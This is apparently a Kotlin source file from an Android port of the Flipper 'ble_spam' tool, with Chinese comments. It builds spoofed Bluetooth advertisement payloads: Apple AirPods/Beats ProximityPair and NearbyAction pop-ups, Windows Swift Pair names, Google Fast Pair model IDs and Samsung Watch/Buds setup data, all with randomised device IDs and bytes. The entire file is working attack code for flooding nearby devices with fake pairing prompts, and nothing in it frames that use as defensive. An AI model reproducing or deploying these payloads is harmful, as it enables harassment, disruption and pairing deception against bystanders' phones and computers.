package com.s3flipper.bleadv

import java.util.Random

/** 一条广播：要么厂商数据，要么服务数据（Android 会自己补 AD 长度/类型和公司 ID） */
class AdvData(
    val manufacturerId: Int = 0,
    val manufacturerData: ByteArray? = null,
    val serviceUuid: String? = null,
    val serviceData: ByteArray? = null
)

/**
 * 广播内容构造，和 ESP32 固件 1.3.x 里那套完全一致：
 *   Apple ProximityPair / NearbyAction、Windows Swift Pair、Google Fast Pair、Samsung
 * 这里的字节都是“公司 ID 之后”的部分，Android 会补 [len][0xFF][id_lo][id_hi] 前缀。
 */
object Payloads {

    data class AppleDev(val name: String, val id: Int)

    /** 只放音频设备：AirPods / Beats 全系（来源 Flipper ble_spam 的 apple_devices 表） */
    val APPLE_AUDIO = listOf(
        AppleDev("AirPods Pro", 0x0E20),
        AppleDev("AirPods Pro 2", 0x1420),
        AppleDev("AirPods Pro 2 USB-C", 0x2420),
        AppleDev("AirPods 4 ANC", 0x2820),
        AppleDev("AirPods 4", 0x2920),
        AppleDev("AirPods Max USB-C", 0x2B20),
        AppleDev("Beats Powerbeats Pro 2", 0x2C20),
        AppleDev("Beats Solo 3", 0x0620),
        AppleDev("AirPods Max", 0x0A20),
        AppleDev("Beats Flex", 0x1020),
        AppleDev("AirPods", 0x0220),
        AppleDev("AirPods 2", 0x0F20),
        AppleDev("AirPods 3", 0x1320),
        AppleDev("Powerbeats 3", 0x0320),
        AppleDev("Powerbeats Pro", 0x0B20),
        AppleDev("Beats Solo Pro", 0x0C20),
        AppleDev("Beats Studio Buds", 0x1120),
        AppleDev("Beats X", 0x0520),
        AppleDev("Beats Studio 3", 0x0920),
        AppleDev("Beats Studio Pro", 0x1720),
        AppleDev("Beats Fit Pro", 0x1220),
        AppleDev("Beats Studio Buds+", 0x1620),
        AppleDev("Beats Solo 4", 0x2520),
        AppleDev("Beats Solo Buds", 0x2620),
        AppleDev("Powerbeats Fit", 0x2F20)
    )

    private val NA_ACTIONS = intArrayOf(
        0x13, 0x24, 0x05, 0x27, 0x20, 0x19, 0x1E,
        0x09, 0x2F, 0x02, 0x0B, 0x01, 0x06, 0x0D, 0x2B
    )

    private val WIN_NAMES = arrayOf(
        "Surface Pen", "Surface Buds", "Arc Mouse", "Xbox Controller", "Surface Headphones"
    )

    private val FP_MODELS = intArrayOf(
        0x0001F0, 0x000047, 0x00000A, 0x00000B, 0x00000D, 0x000007, 0x000009,
        0x000048, 0x001000, 0x00B727, 0x01E5CE, 0x0200F0, 0x00F7D4, 0x1E89A7,
        0x0577B1, 0x05A9BC, 0xCD8256, 0x821F66, 0xF52494, 0x718FA4, 0x92BBBD,
        0xD446A7, 0x2D7A23, 0x038B91, 0x02F637, 0x04ACFC, 0x04AA91, 0x05A963
    )

    private val WATCH_MODELS = intArrayOf(
        0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07,
        0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x11, 0x12, 0x13
    )

    private val BUDS_MODELS = intArrayOf(
        0xEE7A0C, 0x9D1700, 0x39EA48, 0xA7C62C,
        0x850116, 0x3D8F41, 0x3B6D02, 0xAE063C
    )

    /**
     * Apple ProximityPair（配对弹窗），27 字节：
     *   07 19 | prefix | idH idL | 55 | 电量x3 | 00 00 | 随机x16
     * 加上 Android 补的 [1E FF 4C 00] 就是完整的 31 字节广播。
     */
    fun applePP(r: Random): AdvData {
        val dev = APPLE_AUDIO[r.nextInt(APPLE_AUDIO.size)]
        val b = ByteArray(27)
        var i = 0
        b[i++] = 0x07.toByte()
        b[i++] = 0x19.toByte()
        b[i++] = 0x07.toByte()                       // 0x07 = 新设备；0x01 = “不是你的设备”
        b[i++] = ((dev.id shr 8) and 0xFF).toByte()
        b[i++] = (dev.id and 0xFF).toByte()
        b[i++] = 0x55.toByte()
        repeat(3) { b[i++] = (r.nextInt(256)).toByte() }   // 电量
        b[i++] = 0x00.toByte()
        b[i++] = 0x00.toByte()
        repeat(16) { b[i++] = (r.nextInt(256)).toByte() }  // 加密段
        return AdvData(manufacturerId = 0x004C, manufacturerData = b)
    }

    /** Apple NearbyAction（电视/动作弹窗）：Flags 由系统补，这里给 0F 05 flags action 随机x3 */
    fun appleNA(r: Random): AdvData {
        val action = NA_ACTIONS[r.nextInt(NA_ACTIONS.size)]
        var flags = 0xC0
        if (action == 0x20 && r.nextBoolean()) flags--
        if (action == 0x09 && r.nextBoolean()) flags = 0x40

        val b = ByteArray(7)
        b[0] = 0x0F.toByte()
        b[1] = 0x05.toByte()
        b[2] = flags.toByte()
        b[3] = action.toByte()
        b[4] = r.nextInt(256).toByte()
        b[5] = r.nextInt(256).toByte()
        b[6] = r.nextInt(256).toByte()
        return AdvData(manufacturerId = 0x004C, manufacturerData = b)
    }

    /** Windows Swift Pair：名字必须在厂商数据里 */
    fun windowsPayload(r: Random): AdvData {
        val name = WIN_NAMES[r.nextInt(WIN_NAMES.size)].toByteArray(Charsets.UTF_8)
        val b = ByteArray(3 + name.size)
        b[0] = 0x03.toByte()
        b[1] = 0x00.toByte()
        b[2] = 0x80.toByte()
        System.arraycopy(name, 0, b, 3, name.size)
        return AdvData(manufacturerId = 0x0006, manufacturerData = b)
    }

    /** Google Fast Pair：服务数据 UUID 0xFE2C + 3 字节 model */
    fun fastPair(r: Random): AdvData {
        val m = FP_MODELS[r.nextInt(FP_MODELS.size)]
        val b = ByteArray(3)
        b[0] = ((m shr 16) and 0xFF).toByte()
        b[1] = ((m shr 8) and 0xFF).toByte()
        b[2] = (m and 0xFF).toByte()
        return AdvData(
            serviceUuid = "0000fe2c-0000-1000-8000-00805f9b34fb",
            serviceData = b
        )
    }

    /** Samsung Galaxy Watch EasySetup */
    fun samsungWatch(r: Random): AdvData {
        val model = WATCH_MODELS[r.nextInt(WATCH_MODELS.size)]
        val b = byteArrayOf(
            0x01, 0x00, 0x02, 0x00, 0x01, 0x01,
            0xFF.toByte(), 0x00, 0x00, 0x43, model.toByte()
        )
        return AdvData(manufacturerId = 0x0075, manufacturerData = b)
    }

    /** Samsung Galaxy Buds（27 字节厂商数据） */
    fun samsungBuds(r: Random): AdvData {
        val m = BUDS_MODELS[r.nextInt(BUDS_MODELS.size)]
        val b = byteArrayOf(
            0x42, 0x09, 0x81, 0x02, 0x14, 0x15, 0x03, 0x21,
            0x01, 0x09,
            ((m shr 16) and 0xFF).toByte(),
            ((m shr 8) and 0xFF).toByte(),
            0x01,
            (m and 0xFF).toByte(),
            0x06, 0x3C, 0x94.toByte(), 0x8E.toByte(),
            0x00, 0x00, 0x00, 0x00, 0xC7.toByte(), 0x00,
            0x10, 0xFF.toByte(), 0x75
        )
        return AdvData(manufacturerId = 0x0075, manufacturerData = b)
    }
}
